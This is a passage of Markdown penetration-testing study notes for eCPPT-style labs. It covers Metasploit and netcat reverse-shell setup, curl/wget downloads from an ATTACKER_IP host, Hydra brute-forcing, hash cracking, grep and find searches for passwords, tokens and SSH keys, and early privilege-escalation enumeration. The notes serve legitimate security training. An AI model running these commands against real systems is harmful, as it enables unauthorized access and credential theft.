→ search known vulnerability
→ read affected-version requirements
→ reproduce safely in lab
→ exploit only if matched
```

</details>

<details>
<summary>Web Stop Condition</summary>

A branch is complete when you have either: a reproducible finding with evidence, or a documented negative result and a reason to move to the next attack surface.

</details>

<details>
<summary>Tool Notes — Web Testing</summary>

**Tool: cURL**  
**Information:** Displays HTTP status, headers, redirects, cookies, and response bodies for a request.  
**Comment:** Use it to reproduce one browser request at a time and compare responses while changing a single input.  
**Install if missing in Kali:**

```bash
sudo apt update
sudo apt install -y curl
command -v curl
```

**Tool: Burp Suite Community / OWASP ZAP**  
**Information:** Captures and lets you inspect or replay browser requests, including headers, parameters, and cookies.  
**Comment:** Configure the browser proxy, browse the authorized lab application, then resend one request with one controlled change.  
**Install if missing in Kali:**

```bash
sudo apt update
sudo apt install -y burpsuite zaproxy
command -v burpsuite zaproxy
```

**Tool: SQLMap**  
**Information:** Tests a supplied request for SQL injection and reports injectable parameters and database clues.  
**Comment:** Use only after manually identifying a candidate parameter in an authorized lab. Start with a single URL or saved request and review each finding.  
**Install if missing in Kali:**

```bash
sudo apt update
sudo apt install -y sqlmap
command -v sqlmap
```

</details>

<details>
<summary>Quick Explanations</summary>

- **SQL injection (SQLi):** Happens when an application mixes user input into a database query unsafely. A changed response can be a clue; confirm it safely in the authorized lab.
- **Cross-site scripting (XSS):** Untrusted input is returned as browser code and runs in a visitor’s page. It affects the browser, rather than directly giving a server shell.
- **Command injection:** User input is accidentally included in an operating-system command. A harmless test response can show whether input reaches a command interpreter.
- **Path traversal / LFI:** A file path can be changed to read files outside the intended folder; LFI means the application includes a local file.
- **IDOR:** An application checks that you are logged in but fails to check whether you are allowed to access a particular user’s object.

</details>

<details>
<summary>Tool Quick Guide</summary>

- **curl** — Sends a web request and prints the status, headers, and body. Use it to repeat a request while changing one parameter at a time.
- **Burp Suite / OWASP ZAP** — Intercept browser traffic so you can inspect and resend requests. Use them to see exactly what the browser sends and how the app responds.
- **WhatWeb** — Guesses the website’s server and framework technologies. Use it as an initial clue, not as proof of a vulnerability.
- **Gobuster / FFUF / Feroxbuster** — Try likely page and file names from a wordlist. Use them to find hidden routes, then open results manually.
- **SQLMap** — Automates checks for SQL injection in a URL or saved request. Use it only after identifying a candidate input in an authorized lab; inspect and verify its findings.
- **Browser developer tools** — Show page source, scripts, storage, and network requests. Use them to understand client-side behavior and identify requests to test.

</details>

</details>

## Linux Module 04: Exploitation and Initial Access

<details>
<summary>Expand module notes — 04 — Exploitation & Initial Access</summary>

**Related concepts:** [03 — Web Application Testing](#linux-module-03-web-application-testing) · [05 — Linux Credential Attacks & Secrets](#linux-module-05-credential-attacks-and-secrets) · [06 — Linux Privilege Escalation](#linux-module-06-privilege-escalation) · [09 — Linux Post-Exploitation & Internal Enumeration](#linux-module-09-post-exploitation-and-internal-enumeration) · [12 — Linux Assessment Workflow](#linux-module-12-assessment-workflow)

> **Format:** commands first. Explanation = flags/options only. Use only against authorized eCPPT/CTF targets.

<details>
<summary>Searchsploit</summary>

```bash
searchsploit SERVICE VERSION
```

- `searchsploit` → searches the local Exploit-DB index.
- `SERVICE VERSION` → search terms used to find matching exploits.

```bash
searchsploit -m 12345
```

- `-m` → copies the selected exploit to the current directory for review/editing.
- `12345` → exploit ID.

</details>

<details>
<summary>Metasploit</summary>

```bash
msfconsole
```

- `msfconsole` → opens the Metasploit console.

```txt
search TYPE:exploit NAME
```

- `TYPE:exploit` → limits results to exploit modules.
- `NAME` → search term.

```txt
info MODULE
```

- `info` → displays module information, options and references.

```txt
use MODULE
```

- `use` → selects the module.

```txt
show options
```

- `show options` → displays required and optional module settings.

```txt
set RHOSTS TARGET
set RPORT PORT
set LHOST ATTACKER_IP
set LPORT 4444
run
```

- `RHOSTS` → remote target address.
- `RPORT` → remote target port.
- `LHOST` → local callback/listener address.
- `LPORT` → local callback/listener port.
- `run` → executes the selected module.

</details>

<details>
<summary>Netcat Listener</summary>

```bash
nc -lvnp 4444
```

- `-l` → listen mode.
- `-v` → verbose output.
- `-n` → do not perform DNS resolution.
- `-p 4444` → listen on port 4444.

</details>

<details>
<summary>Python PTY</summary>

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

- `-c` → executes the supplied Python code.
- `pty.spawn()` → starts a pseudo-terminal.
- `/bin/bash` → launches Bash inside the PTY.

</details>

<details>
<summary>Find Available Shells</summary>

```bash
which bash sh python3 python perl
```

- `which` → shows the executable path when the command exists.

</details>

<details>
<summary>Simple File Transfer — Tester Side</summary>

```bash
python3 -m http.server 8000
```

- `-m http.server` → starts Python's built-in HTTP server module.
- `8000` → listening port.

</details>

<details>
<summary>Download from Lab Target</summary>

```bash
curl http://ATTACKER_IP:8000/file
wget http://ATTACKER_IP:8000/file
```

- `curl` → downloads/requests the file.
- `wget` → downloads the file.

</details>

<details>
<summary>Check Current Shell</summary>

```bash
echo $SHELL
id
whoami
```

- `echo $SHELL` → displays the configured shell path.
- `id` → displays UID/GID and group memberships.
- `whoami` → displays the current username.

</details>

<details>
<summary>Exploit Failure Checks</summary>

```txt
check version
→ check architecture
→ check RHOST/RPORT
→ check LHOST/LPORT
→ check required authentication
→ read exploit source
→ reproduce manually
```

</details>

# Exploit Decision Workflow

For each exploit, use this structure:

```txt
EXPLOIT / VULNERABILITY
→ What it is
→ When to choose it
→ Command order
→ What output confirms it worked
→ If output is different, identify the failure stage
→ Choose the next method
```

<details>
<summary>Method Selection</summary>

```txt
Known product + version
→ public exploit search
→ matching framework module if available
→ manual exploit if no suitable module

Web service
→ endpoint discovery
→ input discovery
→ vulnerability validation
→ matching exploitation method

Command execution confirmed
→ establish access
→ stabilize shell
→ enumerate again

Exploit fails
→ version check
→ target/port check
→ exploit requirements check
→ payload/access-method check
→ alternate method
```

</details>

<details>
<summary>Expected-Output Rule</summary>

Every command in this module should have three lines of notes:

```txt
COMMAND
Expected: what successful output looks like
If not: which check/method comes next
```

</details>

<details>
<summary>Failure-Driven Learning</summary>

Do not repeat an exploit blindly. Record the exact failure:

```txt
Wrong version
Wrong port
Missing requirement
Target not vulnerable
Exploit execution failed
Access obtained but shell unavailable
Shell obtained but unstable
```

Then move to the matching fallback method.

</details>

<details>
<summary>After Successful Initial Access</summary>

```txt
Verify identity
→ verify host
→ stabilize shell if required
→ enumerate local system
→ move to the appropriate privilege-escalation module
```

</details>

# Practical Exploitation Decision Tree

> **For each candidate vulnerability:** identify → choose the least-complex matching method → validate → escalate only if necessary.

<details>
<summary>Method Order</summary>

```txt
1. Confirm service/version
2. Search for a matching known vulnerability
3. Inspect exploit requirements
4. Configure the matching module
5. Execute in the lab
6. If successful → stabilize and enumerate
7. If unsuccessful → diagnose the failure
8. If no matching exploit → test the vulnerability manually
9. If still no path → return to service enumeration
```

</details>

<details>
<summary>Failure Branches</summary>

```txt
Wrong version
→ re-enumerate version

Correct version + wrong configuration
→ fix target/callback/module settings

Correct configuration + failure
→ inspect exploit requirements/source

No public exploit
→ manual validation

Manual validation negative
→ next vulnerability/service
```

</details>

<details>
<summary>After Access</summary>

```txt
Shell
→ whoami / id
→ hostname
→ network enumeration
→ privilege escalation module
```

**Expected:** a stable, usable session and enough information to choose the next module.

</details>

# eCPPT Coverage Upgrade — Metasploit + Exploit Development

<details>
<summary>Metasploit Beginner Workflow</summary>

```txt
service/version
→ search
→ info
→ use
→ show options
→ set required values
→ check (when supported)
→ run/exploit
→ session
→ stabilize
→ enumerate again
```

Useful commands:

```txt
search <term>
info <module>
use <module>
show options
show payloads
set RHOSTS TARGET
set RPORT PORT
set LHOST ATTACKER_IP
set LPORT 4444
check
run
sessions
sessions -i ID
background
```

- `search` → finds modules.
- `info` → shows module details and requirements.
- `use` → selects a module.
- `show options` → displays configurable options.
- `set` → assigns a module value.
- `check` → tests exploitability when the module supports it.
- `run` / `exploit` → executes the module.
- `sessions` → lists sessions.
- `sessions -i` → interacts with a session.
- `background` → sends a session to the background.

</details>

<details>
<summary>Metasploit Failure Path</summary>

```txt
module fails
→ read error
→ verify version
→ verify RHOSTS/RPORT
→ verify required credentials
→ verify payload/LHOST/LPORT
→ check target architecture/configuration
→ inspect module source/requirements
→ manual exploitation or another module
```

</details>

<details>
<summary>Exploit Modification</summary>

When Searchsploit gives a promising exploit:

```txt
copy exploit
→ read code
→ identify target/version assumptions
→ identify hard-coded IP/port/path
→ modify only required values
→ run syntax check
→ test in lab
→ document what changed
```

</details>

<details>
<summary>Buffer Overflow / x86 Learning Path</summary>

```txt
crash program
→ reproduce crash
→ determine controllable input
→ calculate offset
→ control instruction pointer
→ identify bad characters
→ identify usable return address
→ construct payload
→ test in lab
→ stabilize shell
```

Core tools/concepts to know:

```txt
msf-pattern_create
msf-pattern_offset
EIP
ESP
offset
bad characters
JMP ESP
NOP sled
shellcode
```

For each exploit-development lab, record:

```txt
crash input
offset
EIP control proof
bad characters removed
return address
payload size
final result
```

</details>

<details>
<summary>Reverse Shell Troubleshooting</summary>

```txt
No callback
├─ wrong LHOST?
├─ wrong interface/IP?
├─ wrong LPORT?
├─ listener running?
├─ target can reach callback?
├─ payload architecture correct?
├─ shell executed?
└─ egress restriction?
```

</details>

<details>
<summary>Initial Access Decision Tree</summary>

```txt
Username known?
├─ no → username enumeration
└─ yes
   ↓
Password candidate known?
├─ no → spraying / credential discovery / lab-approved brute force
└─ yes → authenticate
   ↓
Remote service accessible?
├─ no → enumerate another service
└─ yes → obtain access → stabilize → local enumeration
```

</details>

<details>
<summary>Tool Notes — Exploitation & Initial Access</summary>

**Tool: Searchsploit**  
**Information:** Searches the local Exploit-DB index and shows candidate exploit references and paths.  
**Comment:** Search using the exact service and version, then read the candidate source and requirements before adapting anything to an authorized lab.  
**Install if missing in Kali:**

```bash
sudo apt update
sudo apt install -y exploitdb
command -v searchsploit
```

**Tool: Metasploit Framework**  
**Information:** Provides module details, required options, check support, and session output for supported lab targets.  
**Comment:** Use after confirming the service/version match; inspect module information and options before running, and record the result.  
**Install if missing in Kali:**

```bash
sudo apt update
sudo apt install -y metasploit-framework
command -v msfconsole
```

**Tool: Netcat (nc)**  
**Information:** Shows listener connections and basic TCP connectivity.  
**Comment:** Start a listener only when a lab exercise requires a callback, and verify the address/port are reachable from the target environment.  
**Install if missing in Kali:**

```bash
sudo apt update
sudo apt install -y netcat-openbsd
command -v nc
```

</details>

<details>
<summary>Quick Explanations</summary>

- **Exploit:** Code or a request that uses a specific weakness. A matching product name is not enough; confirm the version, configuration, and requirements first.
- **Reverse shell:** The target starts a connection back to your lab machine and attaches a command prompt to it. It needs a reachable listener and the correct lab network address.
- **PTY:** A pseudo-terminal makes a basic shell behave more like a normal interactive terminal, including better input and job control.
- **Buffer overflow:** A program receives more data than its buffer can hold. In a controlled x86 lab, the lesson is to observe the crash and understand which saved control values were affected.
- **EIP / ESP:** In 32-bit x86, EIP points to the next instruction and ESP points to the current stack. They matter in classic stack-overflow exercises because input may affect control flow.
- **Bad characters:** Bytes that get changed, cut off, or interpreted specially while input travels to a program; identifying them helps explain why a lab payload is corrupted.

</details>

<details>
<summary>Tool Quick Guide</summary>

- **Searchsploit** — Searches a local list of published exploit examples by product/version. Use it to find leads, then read the code and confirm the target matches.
- **Metasploit (msfconsole)** — Loads modules that check or exercise known vulnerabilities and manages lab sessions. Use it after confirming the module fits the service and version.
- **Netcat (nc)** — Makes simple TCP connections and can listen for a lab connection. Use it to check reachability or receive a callback when the lab requires one.
- **Python HTTP server** — Shares files from the current folder over HTTP. Use it for a lab file transfer; run it from a folder containing only the file you intend to share.
- **curl / wget** — Download a file from a URL and save it locally. Use them to retrieve an allowed lab file from a reachable server.
- **which / command -v** — Shows whether a command exists and where it is installed. Use it when checking available shells or tools.

</details>

</details>

## Linux Module 05: Credential Attacks and Secrets

<details>
<summary>Expand module notes — 05 — Linux Credential Attacks & Secrets</summary>

**Related concepts:** [04 — Exploitation & Initial Access](#linux-module-04-exploitation-and-initial-access) · [06 — Linux Privilege Escalation](#linux-module-06-privilege-escalation) · [09 — Linux Post-Exploitation & Internal Enumeration](#linux-module-09-post-exploitation-and-internal-enumeration) · [12 — Linux Assessment Workflow](#linux-module-12-assessment-workflow)

> **Format:** commands first. Explanation = flags/options only. Use only against authorized lab targets.

<details>
<summary>Hydra — SSH</summary>

```bash
hydra -l USER -P /usr/share/wordlists/rockyou.txt TARGET ssh
```

- `-l` → one username.
- `-P` → password wordlist.
- `TARGET` → target host.
- `ssh` → selects the SSH module.

</details>

<details>
<summary>Hydra — HTTP POST Form</summary>

```bash
hydra -l USER -P WORDLIST TARGET http-post-form '/login:user=^USER^&pass=^PASS^:F=Invalid'
```

- `http-post-form` → selects HTTP POST-form authentication.
- `^USER^` → Hydra replaces this with each username.
- `^PASS^` → Hydra replaces this with each password.
- `F=` → failure condition used to identify an unsuccessful login.

</details>

<details>
<summary>John the Ripper</summary>

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt HASHFILE
```

- `--wordlist` → tells John which password list to use.
- `HASHFILE` → file containing the hashes.

```bash
john --show HASHFILE
```

- `--show` → displays passwords John has already recovered.

</details>

<details>
<summary>Identify Hash Format</summary>

```bash
hashid 'HASH'
hash-identifier
```

- `hashid` → suggests possible hash algorithms from the supplied value.
- `hash-identifier` → interactive hash-format identification tool.

</details>

<details>
<summary>Hashcat — Dictionary Attack</summary>

```bash
hashcat -m MODE hashes.txt /usr/share/wordlists/rockyou.txt
```

- `-m` → selects the hash mode/algorithm.
- `hashes.txt` → input hash file.
- last argument → password wordlist.

</details>

<details>
<summary>Hashcat — Show Recovered Passwords</summary>

```bash
hashcat -m MODE hashes.txt --show
```

- `--show` → displays recovered hashes/passwords from the potfile.

</details>

<details>
<summary>Hashcat — Rules</summary>

```bash
hashcat -m MODE hashes.txt WORDLIST -r /usr/share/hashcat/rules/best64.rule
```

- `-r` → applies a rule file to transform wordlist entries.
- `best64.rule` → common built-in mutation ruleset.

</details>

<details>
<summary>Search Configuration Files</summary>

```bash
grep -RniE 'password|passwd|secret|token|api_key' /PATH 2>/dev/null
```

- `-R` → searches recursively.
- `-n` → shows line numbers.
- `-i` → case-insensitive matching.
- `-E` → enables extended regular expressions.
- `2>/dev/null` → hides permission/error messages.

</details>

<details>
<summary>Find SSH Keys</summary>

```bash
find /home -type f \( -name 'id_rsa' -o -name 'id_ed25519' \) 2>/dev/null
```

- `-type f` → searches regular files.
- `-name` → matches the filename.
- `-o` → OR condition.
- `2>/dev/null` → hides permission errors.

</details>

<details>
<summary>Environment Variables</summary>

```bash
env
printenv
```

- `env` → displays environment variables.
- `printenv` → displays environment variables or a selected variable.

</details>

<details>
<summary>Credential Workflow</summary>

```txt
username
→ password/key/hash
→ identify format
→ John/Hashcat if hash
→ test recovered credential only in scope
→ record source + account + access obtained
```

</details>

# Practical Credential Paths

> **Sequence:** identify credential source → identify format → choose the matching method → verify → move to the next source if unsuccessful.

<details>
<summary>Password Authentication</summary>

```txt
Identify username
→ identify service
→ confirm authentication method
→ use the appropriate lab credential-testing command
→ verify successful authentication
```

**Expected:** valid authentication or a clear failure result.

**If unsuccessful:** check username, service/port, password policy and lockout behavior before changing methods.

</details>

<details>
<summary>Hashes</summary>

```txt
Obtain hash
→ identify hash format
→ choose John or Hashcat
→ choose wordlist/rules
→ run
→ check recovered results
```

```bash
john --show HASHFILE
hashcat -m MODE hashes.txt --show
```

- `--show` → displays previously recovered credentials.
- `-m` → selects the Hashcat hash mode.

**If no result:** verify hash format → change wordlist → use rules → move to another credential source.

</details>

<details>
<summary>Configuration / Secrets</summary>

```txt
Find config files
→ search for password/token/key strings
→ identify account/service
→ validate credential in scope
```

**Expected:** usable credential, token or key.

**If nothing useful:** check environment variables, application files and user-specific files.

</details>

# Linux Credential Discovery & Initial Access

<details>
<summary>Username Enumeration</summary>

```txt
service exposed
→ identify authentication mechanism
→ enumerate candidate usernames
→ validate candidates
→ save valid usernames
→ move to spraying/credential testing
```

</details>

<details>
<summary>Password Spraying</summary>

```txt
valid usernames
→ check password policy/lockout information
→ choose an authorized candidate password
→ spray carefully
→ validate successful account
→ test where the credential works
```

**Spraying:** one/few passwords across many users.  
**Brute force:** many passwords against one/few users.

</details>

<details>
<summary>Hash Workflow</summary>

```txt
hash obtained
→ identify format
→ select John/Hashcat mode
→ dictionary
→ rules/mutations
→ show recovered result
→ validate credential in scope
```

</details>

<details>
<summary>Credential Reuse Rule</summary>

```txt
credential discovered
→ identify account
→ test SSH, FTP, SMB/Samba or application access only when the service is exposed and in scope
→ if denied → do not assume credential is invalid
→ check domain/local context and service requirements
```

</details>

<details>
<summary>Credential Stop Condition</summary>

If a credential cannot be validated after checking account context, service and format, record it and continue enumeration instead of repeatedly retrying the same secret.

</details>

<details>
<summary>Tool Notes — Credentials & Secrets</summary>

**Tool: Hydra**  
**Information:** Reports whether supplied test credentials authenticate to a specified service.  
**Comment:** Use only with lab-provided accounts, lists, and rate limits; first confirm the service and login form syntax to avoid false results.  
**Install if missing in Kali:**

```bash
sudo apt update
sudo apt install -y hydra
command -v hydra
```

**Tool: John the Ripper**  
**Information:** Identifies recovered passwords for supported hashes and can show them with `--show`.  
**Comment:** Use on hashes obtained from the authorized exercise; identify the format first and preserve the original hash file.  
**Install if missing in Kali:**

```bash
sudo apt update
sudo apt install -y john
command -v john
```

**Tool: Hashcat**  
**Information:** Tests candidate passwords against a specified hash format and displays recovered matches.  
**Comment:** Use after confirming the hash mode and checking available compute resources; only process exercise-provided or otherwise authorized hashes.  
**Install if missing in Kali:**

```bash
sudo apt update
sudo apt install -y hashcat
command -v hashcat
```

**Tool: hashid**  
**Information:** Suggests possible hash formats from a sample; the result is a shortlist, not proof.  
**Comment:** Run before choosing a John/Hashcat format, then validate against the hash’s known context.  
**Install if missing in Kali:**

```bash
sudo apt update
sudo apt install -y hashid
command -v hashid
```

</details>

<details>
<summary>Quick Explanations</summary>

- **Hash vs. encryption:** A hash is designed to be one-way; cracking tests guesses until one produces the same hash. Encryption is designed to be reversed with the right key.
- **Hash format:** The algorithm or encoding used to create a hash. The same-looking string can fit several formats, so tool guesses need context.
- **Password spraying:** Tries a small number of likely passwords across many authorized lab accounts. This differs from trying many passwords on one account and can trigger account lockouts.
- **Credential reuse:** A password that works on one service may work elsewhere; validate it only on in-scope lab systems and record which account/service accepted it.

</details>

<details>
<summary>Tool Quick Guide</summary>

- **Hydra** — Tests a supplied username/password list against a login service. Use only with lab-approved accounts, lists, and rate limits.
- **John the Ripper** — Tries password guesses against supported hashes and reports matches. Use it when the lab gives you a hash file.
- **Hashcat** — Similar to John, with selectable hash formats and compute options. Use it when you know or have confirmed the hash type.
- **hashid / hash-identifier** — Suggest likely formats for a hash string. Treat suggestions as guesses; confirm using the source/context and test tools.
- **grep** — Searches text files for matching words or patterns. Use it to look for configuration entries such as passwords or tokens in lab files.
- **find** — Searches folders for files matching names or properties. Use it to locate likely SSH keys or configuration files.
- **env / printenv** — Lists environment variables available to the current process. Use it to inspect configuration that may reveal how a lab application is set up.

</details>

</details>

## Linux Module 06: Privilege Escalation

<details>
<summary>Expand module notes — 06 — Linux Privilege Escalation</summary>

**Related concepts:** [05 — Linux Credential Attacks & Secrets](#linux-module-05-credential-attacks-and-secrets) · [09 — Linux Post-Exploitation & Internal Enumeration](#linux-module-09-post-exploitation-and-internal-enumeration) · [10 — Linux Pivoting & Tunneling](#linux-module-10-pivoting-and-tunneling) · [12 — Linux Assessment Workflow](#linux-module-12-assessment-workflow)

> **Learning method:** Understand the objective → run the command → read the output → follow the matching branch → verify the result.

**Scope:** Linux administration, enumeration, service discovery, web-server assessment, and privilege escalation in systems you own or are explicitly authorised to test.

**Safety:** The scripts in this guide are read-only inventory helpers. Do not modify services, scheduled tasks, credentials, or system files on a live target without explicit authorisation.

## How to use this guide

- Work through the modules in order the first time; use the decision workflows during labs.
- Save outputs with timestamps. A finding is a lead, not proof of a vulnerability.
- If a command is missing, identify the distribution and package manager before installing anything.
- Empty output does not prove absence: permissions, containers, minimal distributions, and non-systemd systems affect visibility.

## Guide map

| Part | Modules | Focus |
| --- | --- | --- |
| 1. Linux foundations | 01–07 | System, Bash, identity, filesystem, network, processes and web services |
| 2. Enumeration | 08 | Repeatable baseline collection |
| 3. Core privilege paths | 09–14 | Sudo, SUID/SGID, capabilities, scheduled tasks, credentials, kernel and tools |
| 4. Advanced Linux security | 15–24 | ACLs, PATH, containers, NFS, systemd, process boundaries, authorization, LSM, firewall and package integrity |
| 5. Integrated assessment | 25 | Evidence-led eCPPT workflow |
| 6. Troubleshooting and reference | 26–27 | Common mistakes, quick commands and reporting |
| 7. Quality and remediation | 28 | Script checks, evidence handling and defensive fixes |

**Module pattern:** Objective → commands → interpretation → decision path → expected result/next action. Where a command or feature is distribution-dependent, check the local manual and package version before relying on it.

<details>
<summary>Module 01 — Linux orientation and system identification</summary>

### Objective

Identify the operating system, current identity, privilege level, shell, kernel, and environment before choosing tools.

### First-pass commands

```bash
whoami
id
hostname
pwd
uname -a
cat /etc/os-release
printf 'Shell: %s\n' "$SHELL"
printf 'PATH: %s\n' "$PATH"
date
```

### What to look for

- **whoami:** effective username of the current process.
- **id:** UID, primary GID, and supplementary groups.
- **uname -a:** kernel name, release, architecture, and build information.
- **/etc/os-release:** distribution name and version.
- **PATH:** directories searched when a command is entered without an absolute path.

### Decision path

```txt
id shows uid=0(root)
  → Determine whether this is host root or namespace/container root. Check user namespace mappings, capabilities, mounts and runtime context before concluding that the host is controlled.
  → If host root is confirmed, stop privilege-escalation testing and move to the authorised objective.
id shows a normal UID
  → Continue with users, groups, sudo, and filesystem enumeration.
os-release is missing
  → Try hostnamectl or lsb_release -a if installed.
Architecture is unexpected
  → Identify x86_64, x86, ARM, or container context before selecting tools.
```

### Bash helper — system snapshot

```bash
#!/usr/bin/env bash
# Collect basic host facts without changing system configuration.
set -u

echo '=== IDENTITY ==='
id
echo '=== HOST ==='
hostname
echo '=== OS ==='
if [[ -r /etc/os-release ]]; then cat /etc/os-release; else uname -a; fi
echo '=== KERNEL / ARCHITECTURE ==='
uname -r
uname -m
echo '=== NETWORK ==='
ip -brief address 2>/dev/null || ip addr
echo '=== ROUTES ==='
ip route 2>/dev/null || true
```

**What it does:** Prints identity, host, distribution, kernel, architecture, interfaces, and routes.

**Expected output:** A short system profile. Interfaces may include loopback, Ethernet, Wi-Fi, VPN, or container interfaces.

**Next step:** Normal user → Module 03 and Module 08. UID 0 → establish host versus namespace root before deciding whether the objective is met. Missing ip → note the minimal environment; use ifconfig only if installed or inspect /proc/net/dev.

</details>

<details>
<summary>Module 02 — Bash fundamentals for security work</summary>

### Objective

Understand shell operators and use small scripts to reduce repetitive work.

### Essential operators

| Syntax | Meaning | Example |
| --- | --- | --- |
| ; | Run next command regardless of previous result | pwd; id |
| && | Run next only if previous succeeds | mkdir test && cd test |
| \|\| | Run next only if previous fails | command -v nmap \|\| echo missing |
| \| | Send stdout to another command | ps aux \| grep ssh |
| > | Overwrite file with stdout | id > identity.txt |
| >> | Append stdout | date >> identity.txt |
| 2> | Redirect stderr | find /root 2>errors.txt |
| 2>/dev/null | Discard stderr | find / -name config 2>/dev/null |
| \$(command) | Substitute command output | kernel=\$(uname -r) |

### Exit status and if/else

A command normally returns status 0 for success and a non-zero value for failure. Bash uses that status to decide which branch runs.

```bash
if command -v nmap >/dev/null 2>&1; then
  echo "Nmap is installed"
else
  echo "Nmap is not in PATH"
fi
```

**Explanation:** command -v checks whether a command can be resolved. The first branch runs when the status is zero.

**Expected output:** One of the two messages.

**Next step:** If installed, check nmap --version. If missing, identify the package manager and engagement rules before installing.

### File tests

```bash
file="/etc/passwd"

if [[ -r "$file" ]]; then
  echo "Readable"
else
  echo "Not readable"
fi

if [[ -w "$file" ]]; then
  echo "Writable by this user"
else
  echo "Not writable by this user"
fi

if [[ -x /usr/bin/ssh ]]; then
  echo "SSH binary exists and is executable"
fi
```

- -e exists; -f regular file; -d directory.
- -r readable; -w writable; -x executable/searchable.
- Quote variables such as "\$file" to prevent word splitting and glob expansion.

### Loop — check common tools

```bash
for tool in bash python3 curl wget nmap ss; do
  if command -v "$tool" >/dev/null 2>&1; then
    printf '[+] %-10s available\n' "$tool"
  else
    printf '[-] %-10s missing\n' "$tool"
  fi
done
```

**Expected output:** One line per tool, marked available or missing.

**Next step:** Use tools already available. A missing utility is not a vulnerability.

### Safer script defaults

```bash
#!/usr/bin/env bash
set -u
set -o pipefail
```

- set -u treats use of an unset variable as an error.
- set -o pipefail makes a pipeline fail if a command in it fails, not only the last command.
- Add set -e only when you understand its behaviour; it can stop conditional workflows unexpectedly.

Reference: [GNU Bash Reference Manual](https://www.gnu.org/software/bash/manual/bash.html)

</details>

<details>
<summary>Module 03 — Users, groups, passwords and permissions</summary>

### Objective

Understand who can access files and which group memberships may expose useful resources.

### Commands

```bash
id
getent passwd
getent group
who
w
last -n 10
ls -la /home
ls -l /etc/passwd /etc/shadow
```

### Interpret the output

- /etc/passwd stores account metadata; password hashes are normally not stored there.
- /etc/shadow stores password hash and ageing data and is normally restricted.
- getent queries configured account databases, which may include local files and network identity services.
- who shows logged-in sessions; w adds activity and process information.
- last reads login history where relevant logs are available.
- Groups such as sudo, wheel, adm, docker, lxd, disk, and libvirt deserve context-specific review. Membership alone is not proof of an exploitable path.

### Permission model

```bash
ls -l file
stat file
namei -l /path/to/file
```

Example permission string: -rwxr-x---.

- First character: file type (- file, d directory, l symlink).
- Next three: owner permissions.
- Next three: group permissions.
- Last three: other permissions.
- r read, w write, x execute. For directories, x means traverse/search.

### Bash helper — account and group snapshot

```bash
#!/usr/bin/env bash
# Read-only account and group review.
set -u

echo '=== CURRENT IDENTITY ==='
id
echo '=== CONFIGURED USERS ==='
getent passwd | awk -F: '{printf "%-20s uid=%-6s gid=%-6s home=%s shell=%s\n",$1,$3,$4,$6,$7}'
echo '=== CURRENT USER GROUPS ==='
id -nG
echo '=== HOME DIRECTORIES ==='
ls -la /home 2>/dev/null || echo "Cannot list /home"
echo '=== ACCOUNT FILE PERMISSIONS ==='
ls -l /etc/passwd /etc/shadow 2>/dev/null
```

**What it does:** Lists account metadata, current groups, home directories, and account-file permissions. It does not print password hashes.

**Expected output:** Account names, UID/GID, home paths, shells, group names, and file modes.

**Next step:** Investigate unexpected interactive shells, privileged group memberships, and unusual permissions. Do not access protected password data unless explicitly in scope.

### Decision path

```txt
Unusual privileged group?
  → Identify what resources that group can access.
File writable by current user?
  → Determine whether it is security-relevant and who consumes it.
Readable config contains a secret?
  → Validate whether it is current and identify the owning service/account.
No useful lead?
  → Continue to sudo and scheduled-task checks.
```

</details>

<details>
<summary>Module 04 — Filesystem navigation and file discovery</summary>

### Objective

Find configuration, application, backup, log, and credential locations without dumping the entire filesystem.

### Core commands

```bash
pwd
ls -lah
find /etc -type f -name '*.conf' 2>/dev/null
find /var/www -maxdepth 4 -type f 2>/dev/null
find /opt /srv -maxdepth 4 -type f 2>/dev/null
find /home -maxdepth 3 -type f 2>/dev/null
du -sh /var/log 2>/dev/null
```

### Important locations

| Location | Typical purpose |
| --- | --- |
| /etc | System and service configuration |
| /var/log | System and application logs |
| /var/www | Common web-root location |
| /opt | Optional or third-party applications |
| /srv | Data served by system services |
| /home | User files and shell configuration |
| /root | Root user's home directory |
| /tmp, /var/tmp | Temporary files |
| /proc | Process and kernel information interface |
| /dev | Device nodes |

### Targeted search helper

```bash
#!/usr/bin/env bash
# Search common application paths for config and backup extensions.
set -u

find /etc /opt /srv /var/www -type f \
  \( -iname '*.conf' -o -iname '*.ini' -o -iname '*.bak' -o -iname '*.old' \) \
  -print 2>/dev/null
```

**What it does:** Searches selected directories for common configuration and backup file extensions.

**Expected output:** Matching file paths. No output means no matching files were visible in the searched locations.

**Next step:** Inspect ownership and permissions with stat or ls -l. Read only files relevant to the authorised target. Avoid indiscriminate searches that expose unrelated personal data.

### Decision path

```txt
Config found?
  → Identify its application/service and check permissions.
Backup found?
  → Check whether it is still used and whether it contains stale secrets.
No useful files?
  → Enumerate services and web roots instead of expanding to an unbounded search.
```

</details>

<details>
<summary>Module 05 — Networking and local service discovery</summary>

### Objective

Map interfaces, routes, DNS configuration, listening ports, and locally reachable services.

### Commands

```bash
ip -brief address
ip route
ip neigh
ss -lntup
ss -plant
cat /etc/resolv.conf
cat /etc/hosts
```

### Understand the output

- ip address: assigned addresses and interface state.
- ip route: routing table; the default route identifies the normal next hop.
- ip neigh: neighbour cache, commonly ARP for IPv4.
- ss -lntup: listening TCP/UDP sockets with numeric addresses and process information when permitted.
- /etc/resolv.conf: resolver configuration; it may be managed by another service.

### Port interpretation

- 127.0.0.1:PORT or \[::1\]:PORT — loopback-bound service, usually local-only.
- 0.0.0.0:PORT — service listens on all IPv4 interfaces.
- \[::\]:PORT — IPv6 wildcard; dual-stack behaviour depends on configuration.
- A listening socket does not by itself prove remote reachability.

### Bash helper — listening service inventory

```bash
#!/usr/bin/env bash
# Summarise listening sockets and routes.
set -u

if ! command -v ss >/dev/null 2>&1; then
  echo "ss unavailable; iproute2 may be absent."
  exit 1
fi

echo '=== LISTENING TCP / UDP SOCKETS ==='
ss -lntup
echo '=== ROUTES ==='
if command -v ip >/dev/null 2>&1; then ip route; else echo "ip unavailable"; fi
```

**What it does:** Lists listening sockets and network routes.

**Expected output:** Local ports, protocol, bind address, and sometimes owning process/PID.

**Next step:** Loopback-only service → investigate locally. Externally bound service → identify owner, version, configuration, and intended exposure. Missing process details → correlate with ps and service-manager output.

</details>

<details>
<summary>Module 06 — Processes, services and scheduled tasks</summary>

### Objective

Identify what is running, which account runs it, how it starts, and whether its configuration or dependencies are exposed.

### Process commands

```bash
ps auxww
ps -eo user,pid,ppid,stat,etime,args
pstree -ap 2>/dev/null
```

- USER is process owner; PID is process ID; PPID is parent process ID.
